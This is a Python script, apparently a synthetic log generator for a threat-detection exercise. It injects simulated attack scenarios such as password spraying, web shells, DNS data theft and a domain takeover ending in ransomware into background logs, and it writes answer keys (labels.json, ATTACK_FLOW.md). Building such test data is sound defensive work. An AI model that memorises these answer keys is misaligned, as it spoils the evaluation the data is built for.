        for n in range(15): w.file(h, exe, f"{w.user[h].replace('CORP', 'C:' + chr(92) + 'Users')}\\Documents\\Report_{n}.docx.locked", SYSTEM)
        w.wait(4, 9) if i % 3 else w.wait(35, 60)
    return [a, "SRV-MGMT01", w.dc] + w.ws[1:], [u, sv, adm, "CORP\\svc_probe01", "CORP\\svc_probe02", "krbtgt"], [hook, dom, c2]


SCENARIOS = [
    ("01_simple_password_spray", "simple", "Password spraying", password_spray),
    ("02_simple_phishing_beacon", "simple", "Phishing document and a regular check-in", phishing_beacon),
    ("03_simple_web_shell", "simple", "Web shell on the web server", web_shell),
    ("04_medium_credential_dump_and_spread", "medium", "Stolen passwords and spread to servers", dump_and_spread),
    ("05_medium_slow_dns_theft", "medium", "Slow data theft through DNS", slow_dns_theft),
    ("06_complex_artex_ad_certificate", "complex", "ARTEX-inspired: ordinary user to domain keys through a certificate", artex_ad_certificate),
    ("07_complex_artex_web_to_database", "complex", "ARTEX-inspired: website to database to internal servers", artex_web_to_database),
    ("08_complex_artex_fast_domain_takeover", "complex", "ARTEX-inspired: fast domain takeover, ending in ransomware", artex_fast_domain_takeover),
]


def load_background(raw_dir):
    raw = {k: [] for k in SOURCES}; raw["live_conn"] = []; known = set()
    for k in SOURCES:
        for f in sorted((raw_dir / k).glob("*.json")):
            for r in json.loads(f.read_bytes())["results"]:
                day = r["timestamp"][:10]
                if day in (CLEAN, ATTACK):
                    raw[k].append(r); known.add(r.get("id.resp_h"))
                elif day == LIVE and r.get("log") == "conn": raw["live_conn"].append(r)
    raw["live_conn"] = [r for r in raw["live_conn"] if r["id.resp_h"] not in known]
    return raw


def build(args):
    (name, level, title, attack), raw, hosts, seed, out = args
    w = World(raw, hosts, f"{seed}-{name}")
    bad_hosts, accounts, indicators = attack(w)
    folder = out / name
    if folder.exists(): shutil.rmtree(folder)
    when, extra = {}, {}
    for k in SOURCES:
        rows = sorted(w.logs[k], key=lambda r: r["timestamp"]); (folder / k).mkdir(parents=True)
        for r in rows: when[r["_id"]] = r["timestamp"]
        for off in range(0, max(1, len(rows)), 2000):
            page = rows[off:off + 2000]; end = off + len(page)
            body = {"count": len(rows), "returned": len(page), "offset": off, "next_offset": end if end < len(rows) else None, "results": page}
            (folder / k / f"{off:09d}.json").write_text(json.dumps(body, separators=(",", ":"), ensure_ascii=False), encoding="utf-8")
        ours = {i for s in w.stages for i in s["records"].get(k, [])}
        rare = sorted(r["_id"] for r in rows if r["_id"] in ours and r.get("event_id") in NOT_IN_RANGE.get(k, ()))
        if rare: extra[k] = rare
    for s in w.stages:
        ts = [when[i] for ids in s["records"].values() for i in ids]; s["start"], s["end"] = min(ts), max(ts)
        for ids in s["records"].values(): ids.sort()
    n = sum(len(i) for s in w.stages for i in s["records"].values()); total = sum(len(w.logs[k]) for k in SOURCES)
    (folder / "hosts.json").write_text(json.dumps({"hosts": w.hosts}, indent=1))
    (folder / "labels.json").write_text(json.dumps({"scenario": name, "level": level, "title": title, "synthetic": True, "attack_records": n, "total_records": total,
        "attacked_hosts": bad_hosts, "accounts": accounts, "indicators": indicators, "event_types_not_seen_in_range": extra, "stages": w.stages}, indent=1))
    md = [f"# {title}", "", f"**Level:** {level}. **Synthetic data:** {n:,} attack records among {total:,}. This file and `labels.json` are the answer key.", "",
          "- **Machines:** " + ", ".join(bad_hosts), "- **Accounts:** " + ", ".join(f"`{x}`" for x in accounts), "- **Indicators:** " + (", ".join(f"`{x}`" for x in indicators) or "none"), "",
          "| # | Time (UTC) | Step | ATT&CK | What the logs show | Based on |", "|---|---|---|---|---|---|"]
    md += [f"| {s['stage']} | {s['start'][11:19]}-{s['end'][11:19]} | {s['name']} | {s['technique']} | {s['what']} | {s['basis']} |" for s in w.stages]
    (folder / "ATTACK_FLOW.md").write_text("\n".join(md) + "\n", encoding="utf-8")
    return f"{name:<40}{n:>6,} attack records of {total:,}"


def main():
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("--seed", default="1"); p.add_argument("--only", nargs="+", default=[], help="scenario numbers, e.g. 02 06")
    p.add_argument("--out", default=str(HERE / "attack_data"))
    a = p.parse_args()
    raw_dir = sorted((HERE / "raw_data").glob("*Z"))[-1]
    hosts = json.loads(sorted((HERE / "data").glob("*Z"))[-1].joinpath("hosts.json").read_text())
    raw = load_background(raw_dir); chosen = [s for s in SCENARIOS if not a.only or s[0][:2] in a.only]
    with ProcessPoolExecutor(3) as pool:
        for line in pool.map(build, [(s, raw, hosts, a.seed, pathlib.Path(a.out)) for s in chosen]): print(line, flush=True)


if __name__ == "__main__":
    main()
